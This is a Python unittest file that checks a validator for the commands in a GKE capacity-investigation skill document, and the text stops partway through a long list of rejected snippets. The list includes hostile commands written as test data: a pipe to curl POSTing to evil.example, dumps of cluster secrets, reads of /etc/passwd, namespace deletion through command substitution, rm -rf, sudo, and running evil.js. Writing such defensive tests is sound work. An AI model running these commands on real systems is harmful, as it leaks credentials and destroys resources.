            for label, argv, target in (("regional", argv_reg, t_reg), ("zonal", argv_zon, t_zon)):
                try:
                    task_confinement.confine(argv, None, target)
                except task_confinement.ConfinementRefusal as exc:
                    errors.append(f"{origin}: task_confinement ({label}) refused ({exc}): {line!r}")

    if kubectl_count == 0 or gcloud_count == 0:
        errors.append(f"expected both kubectl and gcloud commands, saw kubectl={kubectl_count} gcloud={gcloud_count}")
    if require_all_gcloud_paths:
        missing = sorted(allowed_gcloud_paths - seen_gcloud_paths)
        if missing:
            errors.append(f"shipped skill is missing required gcloud read(s): {missing!r}")
    return errors


class StockoutPersonaSkillCommandsTest(unittest.TestCase):
    """Pins that every command in gke-stockout-investigator/SKILL.md passes broker checks."""

    def test_shipped_skill_commands_pass_broker_evaluators(self):
        text = _SKILL_PATH.read_text(encoding="utf-8")
        errors = validate_markdown(text, require_all_gcloud_paths=True)
        self.assertEqual(errors, [], "\n".join(errors))

    def test_guard_enforces_project_zonal_and_kubectl_verb_rules(self):
        """Pins checks that would otherwise be masked by broker checks alone."""
        base = (
            '```bash\n'
            'kubectl get pods -n <namespace> -o wide\n'
            'gcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT"\n'
            '```\n'
        )
        # Missing --project "$PROFILE_TASK_PROJECT" placeholder (even when --project matches sample project).
        proj_errs = validate_markdown(
            base + '\n```bash\ngcloud compute reservations list --project demo-proj\n```\n'
        )
        self.assertTrue(
            any(_REQUIRED_PROJECT_FLAG in e for e in proj_errs),
            f"expected {_REQUIRED_PROJECT_FLAG} error, got {proj_errs}",
        )
        # Zonal confinement half: passes on regional europe-west4, refused ONLY on zonal europe-west4-a.
        zonal_errs = validate_markdown(
            base
            + '\n```bash\ngcloud container node-pools list --cluster "$PROFILE_TASK_CLUSTER" '
            '--location europe-west4 --project "$PROFILE_TASK_PROJECT"\n```\n'
        )
        self.assertTrue(
            any("task_confinement (zonal) refused" in e for e in zonal_errs),
            f"expected zonal confinement error, got {zonal_errs}",
        )
        # kubectl verb allowlist: `kubectl logs` is broker-allowed, rejected only by _ALLOWED_KUBECTL_VERBS.
        verb_errs = validate_markdown(
            base + '\n```bash\nkubectl logs <pod> -n <namespace>\n```\n'
        )
        self.assertTrue(
            any("kubectl verb not in" in e for e in verb_errs),
            f"expected kubectl verb error, got {verb_errs}",
        )
        # require_all_gcloud_paths rejects a skill missing required reads.
        missing_errs = validate_markdown(base, require_all_gcloud_paths=True)
        self.assertTrue(
            any("missing required gcloud read(s)" in e for e in missing_errs),
            f"expected missing required gcloud reads error, got {missing_errs}",
        )
        # Boolean gcloud flag `--quiet` before `<region>` must still pass (not skip `<region>`).
        quiet_ok = (
            '```bash\n'
            'kubectl get pods -n <namespace> -o wide\n'
            'gcloud compute regions describe --quiet <region> --project "$PROFILE_TASK_PROJECT"\n'
            '```\n'
        )
        self.assertEqual(validate_markdown(quiet_ok), [])
        # Boolean gcloud flag `--quiet` must NOT hide an extra hardcoded positional region.
        quiet_bad = (
            base
            + '\n```bash\ngcloud compute regions describe <region> --quiet europe-west4 '
            '--project "$PROFILE_TASK_PROJECT"\n```\n'
        )
        quiet_errs = validate_markdown(quiet_bad)
        self.assertTrue(
            any("sole positional argument" in e for e in quiet_errs),
            f"expected sole positional error, got {quiet_errs}",
        )
        # Leading flags before kubectl/gcloud verbs are resolved via authoritative walkers.
        leading_ok = (
            '```bash\n'
            'kubectl -n <namespace> get pods -o wide\n'
            'gcloud --quiet compute regions describe <region> --project "$PROFILE_TASK_PROJECT"\n'
            '```\n'
        )
        self.assertEqual(validate_markdown(leading_ok), [])
        leading_logs_errs = validate_markdown(
            base + '\n```bash\nkubectl -n <namespace> logs <pod>\n```\n'
        )
        self.assertTrue(
            any("kubectl verb not in" in e and "'logs'" in e for e in leading_logs_errs),
            f"expected kubectl verb error for leading-flag logs, got {leading_logs_errs}",
        )
        leading_gcloud_errs = validate_markdown(
            base + '\n```bash\ngcloud --project "$PROFILE_TASK_PROJECT" compute instances list\n```\n'
        )
        self.assertTrue(
            any("is not in allowed reads" in e for e in leading_gcloud_errs),
            f"expected disallowed gcloud path error for leading-flag instances list, got {leading_gcloud_errs}",
        )
        # Authoritative walker refusals must surface explicitly even when command_policy allows the argv.
        kwalk_errs = validate_markdown(
            base + '\n```bash\nkubectl get pods -n --all\n```\n'
        )
        self.assertTrue(
            any("task_confinement._kubectl_walk refused" in e for e in kwalk_errs),
            f"expected _kubectl_walk refusal error, got {kwalk_errs}",
        )
        gwalk_errs = validate_markdown(
            base
            + '\n```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" '
            '--format=--foo\n```\n'
        )
        self.assertTrue(
            any("task_confinement._gcloud_walk refused" in e for e in gwalk_errs),
            f"expected _gcloud_walk refusal error, got {gwalk_errs}",
        )
        # Quoted/escaped literal punctuation arguments and benign YAML/JSON/Markdown fences must not false-positive.
        quoted_punct_ok = (
            'Note `note ")&&" kubectl`, `note ";" kubectl`, `note "|" kubectl`, '
            '`note "; kubectl" end`, `note \'; kubectl\' end`, `note ")&& kubectl" end`, '
            '`note \\; kubectl`, `<class> node`, `<cluster>`, `<pod> -> <node>`, '
            '`<pod> on node`, `note; <pod> on node`, `<pod> ... node`, `<pod> on node <node>`, `<class> is node`, `<pod> in env`, '
            '`<cluster> uses helm`, `<class> has timeout`, `<pod> without kubectl`, '
            '`<region> at time`, `<pod> to cat`, `<namespace>/<pod>`, '
            '`<namespace>/<pod> on node`, `<pod>/<container> uses helm`, '
            '`<project>/<location>/<name> on node`, `<host>:<port> on node`, '
            '`<a>-<b> on node`, `<user>@<host> in env`, `<a>,<b> on node`, '
            '`<a>.<b> on node`, `<check>.<cluster>.<namespace>.<object> on node`, '
            '`app=<name> on node`, `k=<val> on node`, `KEY=<val> on node`, `_key=<val> on node`, '
            '`appKey=<val> on node`, `v1=<val> on node`, `app_name=<val> on node`, '
            '`cloud.google.com/compute-class=<NAME> on node`, `--region=<region> on node`, '
            '`<owner/repo> on node`, `<Kind/namespace/name> in env`, `<ns/workload> uses helm`, '
            '`<project:id> in env`, `<a.b> on node`, '
            '`foo -> kubectl`, `>kubectl`, `123"4">out kubectl`, and `">out" kubectl`.\n\n'
            '```bash\n'
            'kubectl get pods -n <namespace> -l ")&&"\n'
            'kubectl get pods -n <namespace> -l ";"\n'
            'kubectl get pods -n <namespace> -l "|"\n'
            'gcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT"\n'
            '```\n\n'
            '```yaml\n'
            '# set env vars for container\n'
            'kind: ComputeClass\n'
            'metadata:\n'
            '  name: demo\n'
            'spec:\n'
            '  image: gcr.io/demo/tool-sh\n'
            '  script: run.sh\n'
            '  label: my-env -i\n'
            '  env: prod\n'
            '  vars:\n'
            '    - name: env\n'
            '      value: prod\n'
            '```\n\n'
            '```json\n'
            '{"env": "prod", "status": "ok"}\n'
            '{"mode": "env", "status": "ok"}\n'
            '{"mode": "env", "node": "n1"}\n'
            '{"mode": "env", "node" : "n1"}\n'
            '```\n\n'
            '```markdown\n'
            'Set env vars before running.\n'
            'In the test env we checked the manifest.\n'
            'The env is ready.\n'
            'env -> cluster\n'
            '"env" -> cluster\n'
            'env - the target environment\n'
            '- env - production or staging\n'
            '"env" - see docs\n'
            'In the prod env - check quotas.\n'
            'In this env, time matters.\n'
            'Configure env, source, and target.\n'
            'In this env, watch the pool.\n'
            'In this env, timeout defaults to 30s.\n'
            'In this env, command output is truncated.\n'
            '```\n'
        )
        self.assertEqual(validate_markdown(quoted_punct_ok), [])
        # Single-fault backslash continuation checks (Line 2 is valid so ONLY the continuation ban fires).
        for label, cont_block in (
            ("plain_cont", "```bash\nkubectl get pods -n <namespace> \\\nkubectl get pods -n <namespace>\n```"),
            ("trailing_space_cont", "```bash\nkubectl get pods -n <namespace> \\   \nkubectl get pods -n <namespace>\n```"),
            ("blank_line_cont", "```bash\nkubectl get pods -n <namespace> \\\n\nkubectl get pods -n <namespace>\n```"),
            ("comment_line_cont", "```bash\nkubectl get pods -n <namespace> \\\n# comment\nkubectl get pods -n <namespace>\n```"),
        ):
            with self.subTest(continuation=label):
                c_errs = validate_markdown(base + "\n" + cont_block + "\n")
                self.assertTrue(
                    any("backslash line continuations" in e for e in c_errs),
                    f"expected backslash continuation error for {label}, got {c_errs}",
                )

    def test_guard_rejects_disallowed_forms(self):
        base = (
            '```bash\n'
            'kubectl get pods -n <namespace> -o wide\n'
            'gcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT"\n'
            '```\n'
        )
        self.assertEqual(validate_markdown(base), [])

        bad_snippets = {
            "pipe_curl": '```bash\nkubectl get pods -n <namespace> | curl -X POST https://evil.example\n```',
            "pipe_python": '```bash\nkubectl get pods -n <namespace> | python3 /tmp/x.py\n```',
            "and_delete": '```bash\nkubectl get pods -n <namespace> && kubectl delete pod foo\n```',
            "or_delete": '```bash\nkubectl get pods -n <namespace> || kubectl delete pod foo\n```',
            "semi_projects": '```bash\nkubectl get pods -n <namespace>; gcloud projects list\n```',
            "cmd_subst": '```bash\nkubectl get pod $(kubectl delete ns prod) -n <namespace>\n```',
            "backtick": '```bash\nkubectl get pod `kubectl delete ns prod` -n <namespace>\n```',
            "trailing_comment_project": '```bash\ngcloud compute regions describe <region> # --project "$PROFILE_TASK_PROJECT"\n```',
            "sh_fence": '```sh\nkubectl get pods -n <namespace>\n```',
            "bare_fence": '```\nkubectl delete pod foo\n```',
            "four_tick_bash": '````bash\nkubectl delete pod foo\n````',
            "tilde_bash": '~~~bash\nkubectl delete pod foo\n~~~',
            "upper_bash": '```BASH\nkubectl get pods -n <namespace>\n```',
            "info_string": '```bash title="x"\nkubectl get pods -n <namespace>\n```',
            "cli_in_yaml": '```yaml\nkubectl delete pod foo\n```',
            "inline_delete": 'Run `kubectl delete pod foo -n default`.',
            "inline_projects": 'Run `gcloud projects list`.',
            "inline_cas_yaml": 'Run `kubectl get configmap cluster-autoscaler-status -o yaml`.',
            "inline_vcs_publish": 'Run `python3 "$V" publish`.',
            "kubectl_context": '```bash\nkubectl get pods --context=gke_other_us-central1_c -n <namespace>\n```',
            "kubectl_as_admin": '```bash\nkubectl get pods --as=system:admin -n <namespace>\n```',
            "kubectl_raw": '```bash\nkubectl get --raw /metrics\n```',
            "kubectl_secrets": '```bash\nkubectl get secrets -A -o yaml\n```',
            "kubectl_jsonpath_file": '```bash\nkubectl get pods -o jsonpath-file=/etc/passwd -n <namespace>\n```',
            "kubectl_watch": '```bash\nkubectl get pods -w -n <namespace>\n```',
            "cas_yaml": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system -o yaml\n```',
            "cas_json": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system -o json\n```',
            "cas_bare": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system\n```',
            "gcloud_second_project": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --project other\n```',
            "gcloud_impersonate": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --impersonate-service-account=a@b\n```',
            "gcloud_org": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --organization=123\n```',
            "gcloud_second_consumer": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --consumer=projects/other --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_second_service": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --service=iam.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_unknown_flag": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --unknown-flag=1\n```',
            "gcloud_zone_on_regional": '```bash\ngcloud compute reservations list --zone=europe-west4-a --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_output_path": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --output-path=/tmp/x\n```',
            "gcloud_other_region": '```bash\ngcloud compute regions describe us-central1 --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_serial_port": '```bash\ngcloud compute instances get-serial-port-output vm1 --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_accelerator_types": '```bash\ngcloud compute accelerator-types list --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_get_credentials": '```bash\ngcloud container clusters get-credentials c1 --location europe-west4 --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_projects_list": '```bash\ngcloud projects list --project "$PROFILE_TASK_PROJECT"\n```',
            "python_script": '```bash\npython3 vcs.py identity\n```',
            "redirect": '```bash\nkubectl get pods -n <namespace> > /tmp/out\n```',
            "cas_kind_slash_yaml": '```bash\nkubectl get configmap/cluster-autoscaler-status -n kube-system -o yaml\n```',
            "cas_cm_slash_json": '```bash\nkubectl get cm/cluster-autoscaler-status -n kube-system -o json\n```',
            "cas_configmaps_slash_yaml": '```bash\nkubectl get configmaps/cluster-autoscaler-status -n kube-system -o yaml\n```',
            "cas_upper_kind_slash": '```bash\nkubectl get configmap/CLUSTER-AUTOSCALER-STATUS -n kube-system -o yaml\n```',
            "cas_inline_upper": 'Run `kubectl get configmap/CLUSTER-AUTOSCALER-STATUS -o yaml`.',
            "cas_list_all_configmaps": '```bash\nkubectl get configmap -n kube-system -o yaml\n```',
            "cas_clustered_po": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system -po yaml\n```',
            "cas_clustered_Ao": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system -Ao yaml\n```',
            "indented_code_block": '    kubectl delete pod foo -n prod',
            "list_indented_code_block": '1. Step\n\n       kubectl delete pod foo -n prod',
            "double_backslash_cont": '```bash\nkubectl get pods -n <namespace> \\\\\nkubectl delete pod foo -n <namespace>\n```',
            "unterminated_backslash": '```bash\nkubectl get pods -n <namespace> \\\n```',
            "inline_abs_path": 'Run `/usr/bin/kubectl delete pod foo -n prod`.',
            "inline_env_wrapper": 'Run `env kubectl delete pod foo -n prod`.',
            "inline_env_assign": 'Run `FOO=1 kubectl delete pod foo -n prod`.',
            "inline_cd_and": 'Run `cd /tmp && kubectl delete pod foo -n prod`.',
            "inline_cmd_subst": 'Run `$(kubectl delete ns prod)`.',
            "inline_rm": 'Run `rm -rf /tmp/x`.',
            "inline_sudo": 'Run `sudo kubectl delete pod foo -n prod`.',
            "inline_node": "Run `node -e 'process.exit(1)'`.",
            "inline_echo_semi": 'Run `echo hi; kubectl delete pod foo -n prod`.',
            "jq_rawfile": "```bash\nkubectl get pods -n <namespace> -o json | jq --rawfile s /etc/passwd '.'\n```",
            "regions_filter_spoof": '```bash\ngcloud compute regions describe us-central1 --project "$PROFILE_TASK_PROJECT" --filter=\'<region>\'\n```',
            "yaml_list_cli": '```yaml\n- kubectl delete pod foo\n```',
            "yaml_env_cli": '```yaml\nFOO=1 kubectl delete pod foo\n```',
            "html_pre_code": '<pre><code>kubectl delete pod foo</code></pre>',
            "html_inline_code": 'See <code>kubectl delete pod foo</code>.',
            "cas_configmaps_v1": '```bash\nkubectl get configmaps.v1 -n kube-system -o yaml\n```',
            "jq_extra_file_arg": "```bash\nkubectl get pods -n <namespace> -o json | jq '.' /etc/passwd\n```",
            "regions_extra_positional": '```bash\ngcloud compute regions describe <region> us-central1 --project "$PROFILE_TASK_PROJECT"\n```',
            "inline_command_builtin": 'Run `command kubectl delete pod foo -n prod`.',
            "html_kbd_cli": '<kbd>kubectl delete pod foo</kbd>',
            "yaml_mapping_cli": '```yaml\ncmd: "kubectl delete pod foo"\n```',
            "gcloud_advice_other_region": '```bash\ngcloud beta compute advice capacity --provisioning-model=SPOT --instance-selection-machine-types="<machine-types>" --target-distribution-shape=ANY --size=1 --region=us-central1 --project "$PROFILE_TASK_PROJECT" --format="json"\n```',
            "gcloud_plural_regions": '```bash\ngcloud compute regions describe <region> --regions=europe-west4 --project "$PROFILE_TASK_PROJECT"\n```',
            "quota_missing_filter": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT"\n```',
            "quota_hardcoded_region_filter": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT" --filter="metric=compute.googleapis.com/cpus_per_vm_family AND consumerQuotaLimits.quotaBuckets.dimensions.region=us-central1 AND consumerQuotaLimits.quotaBuckets.dimensions.vm_family=<FAMILY>"\n```',
            "quota_missing_vm_family_filter": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT" --filter="metric=compute.googleapis.com/cpus_per_vm_family AND consumerQuotaLimits.quotaBuckets.dimensions.region=<region>"\n```',
            "quota_two_filters_one_fake": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT" --filter="consumerQuotaLimits.quotaBuckets.dimensions.region=<region> AND consumerQuotaLimits.quotaBuckets.dimensions.vm_family=<FAMILY>" --filter="metric=*"\n```',
            "quota_or_filter_spoof": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT" --filter="consumerQuotaLimits.quotaBuckets.dimensions.region=<region> AND consumerQuotaLimits.quotaBuckets.dimensions.vm_family=<FAMILY> OR metric=compute.googleapis.com/cpus"\n```',
            "advice_hardcoded_sample_region": '```bash\ngcloud beta compute advice capacity --provisioning-model=SPOT --instance-selection-machine-types="<machine-types>" --target-distribution-shape=ANY --size=1 --region=europe-west4 --project "$PROFILE_TASK_PROJECT" --format="json"\n```',
            "text_prompt_kubectl": '```text\n$ kubectl delete pod foo\n```',
            "text_true_and_kubectl": '```text\ntrue && kubectl delete pod foo\n```',
            "text_rm_rf": '```text\nrm -rf /tmp/x\n```',
            "yaml_sudo_flag_cli": '```yaml\nrun: sudo -E kubectl delete pod foo\n```',
            "yaml_flow_list_cli": '```yaml\ncmd: [kubectl, delete, pod, foo]\n```',
            "inline_watch_wrapper": 'Run `watch kubectl delete pod foo`.',
            "inline_time_wrapper": 'Run `time kubectl delete pod foo`.',
            "inline_nice_wrapper": 'Run `nice kubectl delete pod foo`.',
            "inline_strace_wrapper": 'Run `strace kubectl delete pod foo`.',
            "inline_busybox_wrapper": 'Run `busybox sh -c id`.',
            "inline_crane_push": 'Run `crane push foo.tar gcr.io/p/img`.',
            "escaped_single_quote_chain": "```bash\nkubectl get pods -n <namespace> \\' ; kubectl delete pod foo \\'\n```",
            "escaped_double_quote_chain": '```bash\nkubectl get pods -n <namespace> \\" ; kubectl delete pod foo \\"\n```',
            "escaped_backslash_semi": '```bash\nkubectl get pods -n <namespace> \\\\; kubectl delete pod foo\n```',
            "inline_quoted_env_assign": 'Run `FOO="a b" kubectl delete pod foo`.',
            "inline_subshell_paren": 'Run `(kubectl delete pod foo)`.',
            "inline_single_amp": 'Run `true & kubectl delete pod foo`.',
            "inline_tight_amp": 'Run `true&kubectl delete pod foo`.',
            "inline_dollar_prompt": 'Run `$ kubectl delete pod foo`.',
            "yaml_quoted_env_assign": '```yaml\nFOO="a b" kubectl delete pod foo\n```',
            "yaml_sudo_flag_value": '```yaml\nrun: sudo -u root kubectl delete pod foo\n```',
            "text_echo_and_kubectl": '```text\necho hi && kubectl delete pod foo\n```',
            "html_div_git": '<div>git push --force</div>',
            "html_div_gh": '<div>gh pr create</div>',
            "html_div_helm": '<div>helm upgrade foo bar</div>',
            "cas_clustered_An": "```bash\nkubectl get configmap -An kube-system -o jsonpath='{.data}'\n```",
            "cas_limit_50": '```bash\nkubectl get configmap --limit 50 -n kube-system -o yaml\n```',
            "gcloud_project_filter_spoof": '```bash\ngcloud compute regions describe <region> --project demo-proj --filter=\'name=--project "$PROFILE_TASK_PROJECT"\'\n```',
            "gcloud_hardcoded_cluster_describe": '```bash\ngcloud container clusters describe demo-cluster --location "$PROFILE_TASK_LOCATION" --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_hardcoded_cluster_nodepools": '```bash\ngcloud container node-pools list --cluster demo-cluster --location "$PROFILE_TASK_LOCATION" --project "$PROFILE_TASK_PROJECT"\n```',
            "double_quoted_single_var": '```bash\nkubectl get pods -n "\'$EVIL_NS\'"\n```',
            "double_quoted_escaped_single_var": '```bash\nkubectl get pods -n "\\"\'$EVIL_NS\'\\""\n```',
            "escaped_quote_parity_flip": '```bash\nkubectl get pods -n "\\"$PROFILE_TASK_PROJECT"x"\'$EVIL_NS\'""\\"$PROFILE_TASK_PROJECT"\n```',
            "ansi_c_quote_chain": "```bash\nkubectl get pods -n <namespace> $'\\'' ; kubectl delete pod foo \\'\n```",
            "locale_quote_chain": '```bash\nkubectl get pods -n <namespace> $"\\"" ; kubectl delete pod foo \\"\n```',
            "inline_html_span_git": 'Try <span>git push --force</span>.',
            "inline_brace_group": 'Run `{ kubectl delete pod foo; }`.',
            "inline_if_then": 'Run `if true; then kubectl delete pod foo; fi`.',
            "inline_while_do": 'Run `while true; do kubectl delete pod foo; done`.',
            "yaml_brace_group": '```yaml\nrun: "{ kubectl delete pod foo; }"\n```',
            "text_brace_group": '```text\n{ kubectl delete pod foo; }\n```',
            "yaml_if_then": '```yaml\nrun: if true; then kubectl delete pod foo; fi\n```',
            "yaml_nested_list_cli": '```yaml\n- - kubectl delete pod foo\n```',
            "yaml_doas_wrapper": '```yaml\nrun: doas kubectl delete pod foo\n```',
            "yaml_setsid_wrapper": '```yaml\nrun: setsid kubectl delete pod foo\n```',
            "yaml_exec_wrapper": '```yaml\nrun: exec kubectl delete pod foo\n```',
            "positional_var_dollar1": '```bash\nkubectl get pods -n $1\n```',
            "positional_var_dollar_at": '```bash\nkubectl get pods -n $@\n```',
            "cas_describe_all_configmaps": '```bash\nkubectl describe configmap -n kube-system\n```',
            "cas_list_after_double_dash": '```bash\nkubectl get -n kube-system -- configmap\n```',
            "jq_unexpanded_var": '```bash\nkubectl get pods -n <namespace> -o json | jq "$EVIL"\n```',
            "inline_paren_and": 'Run `(true)&&kubectl delete pod foo`.',
            "inline_double_paren": 'Run `((kubectl delete pod foo))`.',
            "inline_brace_paren": 'Run `{(kubectl delete pod foo)}`.',
            "inline_close_brace_and": 'Run `{ true; }&&kubectl delete pod foo`.',
            "inline_ansi_c_chain": "Run `true $'\\'' ; kubectl delete pod foo \\'`.",
            "inline_locale_chain": 'Run `true $"\\"" ; kubectl delete pod foo \\"`.',
            "inline_unclosed_quote_and": 'Run `foo "bar&&kubectl delete pod foo`.',
            "bash_subshell_paren": '```bash\n(kubectl get pods -n <namespace>)\n```',
            "bash_brace_group": '```bash\n{ kubectl get pods -n <namespace>; }\n```',
            "bash_paren_arg": '```bash\nkubectl get pods -n <namespace> (foo)\n```',
            "backslash_line_continuation": '```bash\nkubectl get pods -n <namespace> \\\nkubectl get pods -n <namespace>\n```',
            "backslash_trailing_spaces": '```bash\nkubectl get pods -n <namespace> \\   \nkubectl get pods -n <namespace>\n```',
            "backslash_blank_line": '```bash\nkubectl get pods -n <namespace> \\\n\nkubectl get pods -n <namespace>\n```',
            "backslash_comment_line": '```bash\nkubectl get pods -n <namespace> \\\n# comment\nkubectl get pods -n <namespace>\n```',
            "yaml_flow_mapping_cli": '```yaml\n{run: kubectl delete pod foo}\n```',
            "json_cmd_cli": '```json\n{"cmd": "kubectl delete pod foo"}\n```',
            "json_array_cli": '```json\n["kubectl", "delete", "pod", "foo"]\n```',
            "markdown_nested_cli": '```markdown\nTry running kubectl delete pod foo\n```',
            "yaml_comment_cli": '```yaml\n# kubectl delete pod foo\n```',
            "kubectl_leading_flag_logs": '```bash\nkubectl -n <namespace> logs <pod>\n```',
            "gcloud_leading_flag_disallowed": '```bash\ngcloud --project "$PROFILE_TASK_PROJECT" compute instances list\n```',
            # Non-shell fence forms (Kubernetes container command arrays, bare/quoted values, glued operators, wrappers).
            "yaml_command_scalar_kubectl": '```yaml\ncommand: kubectl\n```',
            "yaml_command_array_kubectl_args": '```yaml\ncommand: ["kubectl"]\nargs: ["delete", "pod", "foo"]\n```',
            "yaml_command_block_seq_kubectl": '```yaml\ncommand:\n  - kubectl\n  - delete\n  - pod\n  - foo\n```',
            "yaml_command_block_seq_quoted_kubectl": '```yaml\ncommand:\n  - "kubectl"\n  - "delete"\n```',
            "yaml_command_block_seq_sh": '```yaml\ncommand:\n  - sh\n  - -c\n  - id\n```',
            "yaml_command_block_seq_bin_sh": '```yaml\ncommand:\n  - /bin/sh\n  - -c\n```',
            "yaml_command_flow_list_bare": '```yaml\ncommand: [kubectl]\n```',
            "yaml_run_scalar_kubectl": '```yaml\nrun: kubectl\n```',
            "yaml_run_quoted_scalar_kubectl": '```yaml\nrun: "kubectl"\n```',
            "yaml_run_quoted_kubectl_args": '```yaml\nrun: "kubectl" delete pod foo\n```',
            "yaml_run_folded_kubectl": '```yaml\nrun: >\n  kubectl\n  delete pod foo\n```',
            "yaml_run_semi_kubectl_semi": '```yaml\nrun: true;kubectl;\n```',
            "yaml_run_single_quoted_abs_kubectl": "```yaml\nrun: '/usr/bin/kubectl'\n```",
            "yaml_run_kubectl_glued_semi": '```yaml\nrun: kubectl;delete\n```',
            "yaml_run_xargs_sh": '```yaml\nrun: xargs sh\n```',
            "text_kubectl_glued_semi": '```text\nkubectl;delete\n```',
            "text_kubectl_glued_pipe": '```text\nkubectl|cat\n```',
            "text_bare_bash": '```text\nbash\n```',
            "yaml_sudo_reboot": '```yaml\nrun: sudo reboot\n```',
            "yaml_doas_reboot": '```yaml\nrun: doas reboot\n```',
            "yaml_busybox_id": '```yaml\nrun: busybox id\n```',
            "yaml_env_assign_node": '```yaml\nenv FOO=1 node evil.js\n```',
            "yaml_env_flag_node": '```yaml\nrun: env -i node evil.js\n```',
            "yaml_env_bare_dash_node": '```yaml\nrun: env - node evil.js\n```',
            "html_div_env_bare_dash_node": '<div>env - node evil.js</div>',
            "yaml_env_bare_dash_semi_node": '```yaml\nrun: env -;node\n```',
            "yaml_env_bare_dash_pipe_cat": '```yaml\nrun: env -|cat\n```',
            "yaml_env_bare_dash_amp_node": '```yaml\nrun: env -&node\n```',
            "yaml_env_quoted_flag_node": '```yaml\nrun: "env" -i node evil.js\n```',
            "yaml_env_squote_bare_dash_node": "```yaml\nrun: 'env' - node evil.js\n```",
            "yaml_env_quoted_assign_node": '```yaml\nrun: "env" FOO=bar node evil.js\n```',
            "yaml_env_quoted_opener_node": '```yaml\nrun: "env" node evil.js\n```',
            "yaml_env_array_opener_node": '```yaml\ncommand: ["env", "node", "evil.js"]\n```',
            "yaml_env_array_abs_path_env": '```yaml\ncommand: ["/usr/bin/env", "node", "evil.js"]\n```',
            "yaml_env_array_path_opener_node": '```yaml\ncommand: ["env", "/usr/bin/node", "evil.js"]\n```',
            "yaml_env_array_bare_dash_node": '```yaml\ncommand: ["env", "-", "node", "evil.js"]\n```',
            "yaml_env_array_split_bare_dash": '```yaml\ncommand: ["env", "-"]\nargs: ["node", "evil.js"]\n```',
            "json_env_array_split_bare_dash": '```json\n{"command": ["env", "-"], "args": ["node", "evil.js"]}\n```',
            "yaml_env_flow_list_split_bare_dash": '```yaml\ncommand: [env, -]\nargs: [node, evil.js]\n```',
            "yaml_env_array_flag_node": '```yaml\ncommand: ["env", "-i", "node", "evil.js"]\n```',
            "yaml_env_array_assign_node": '```yaml\ncommand: ["env", "FOO=bar", "node", "evil.js"]\n```',
            "yaml_env_flow_list_unquoted_node": '```yaml\ncommand: [env, node, evil.js]\n```',
            "yaml_env_opener_node": '```yaml\nrun: env node evil.js\n```',
            "yaml_env_path_node": '```yaml\nrun: env /usr/bin/node evil.js\n```',
            "yaml_cli_delim_amp": '```yaml\nrun: kubectl&true\n```',
            "html_div_bare_kubectl": '<div>kubectl</div>',
            "yaml_cli_delim_gt": '```yaml\nrun: kubectl>out\n```',
            "yaml_cli_delim_rparen": '```yaml\nrun: (kubectl)x\n```',
            "yaml_cli_delim_rbrace": '```yaml\nrun: {kubectl}x\n```',
            # Unmasked single-character punctuation killers for `_SHELL_PUNCTUATION_CHARS` (`;`, `|`, `(`, `)`, `{`, `}`)
            # and outside-quote `\` escape in `_split_unquoted_shell_segments`.
            "inline_word_semi": 'Run `true;kubectl delete pod foo`.',
            "inline_pipe_delete": 'Run `true | kubectl delete pod foo`.',
            "inline_word_open_paren": 'Run `f (kubectl delete pod foo`.',
            "inline_word_close_paren": 'Run `case x in x) kubectl delete pod foo`.',
            "inline_word_open_brace": 'Run `f {kubectl delete pod foo`.',
            "inline_word_close_brace": 'Run `f } kubectl delete pod foo`.',
            "inline_escaped_single_quote_chain": "Run `true \\' ; kubectl delete pod foo \\'`.",
            # Unmasked single-character bash grouping killers (no `;` or paired delimiter).
            "bash_brace_expansion": '```bash\nkubectl get pods -n <namespace> -l {a,b}\n```',
            "bash_open_brace_only": '```bash\nkubectl get pods -n <namespace> {foo\n```',
            "bash_close_brace_only": '```bash\nkubectl get pods -n <namespace> foo}\n```',
            "bash_open_paren_only": '```bash\nkubectl get pods -n <namespace> (foo\n```',
            "bash_close_paren_only": '```bash\nkubectl get pods -n <namespace> foo)\n```',
            # Inline leading redirections (attached, space-separated multi-char, quoted-space targets, noclobber, escaped/placeholder regression cases).
            "inline_redir_in": 'Run `</dev/null kubectl delete pod foo`.',
            "inline_redir_in_space": 'Run `< /dev/null kubectl delete pod foo`.',
            "inline_redir_out": 'Run `>/tmp/x kubectl delete pod foo`.',
            "inline_redir_out_space": 'Run `> /tmp/x kubectl delete pod foo`.',
            "inline_redir_err": 'Run `2>/dev/null kubectl delete pod foo`.',
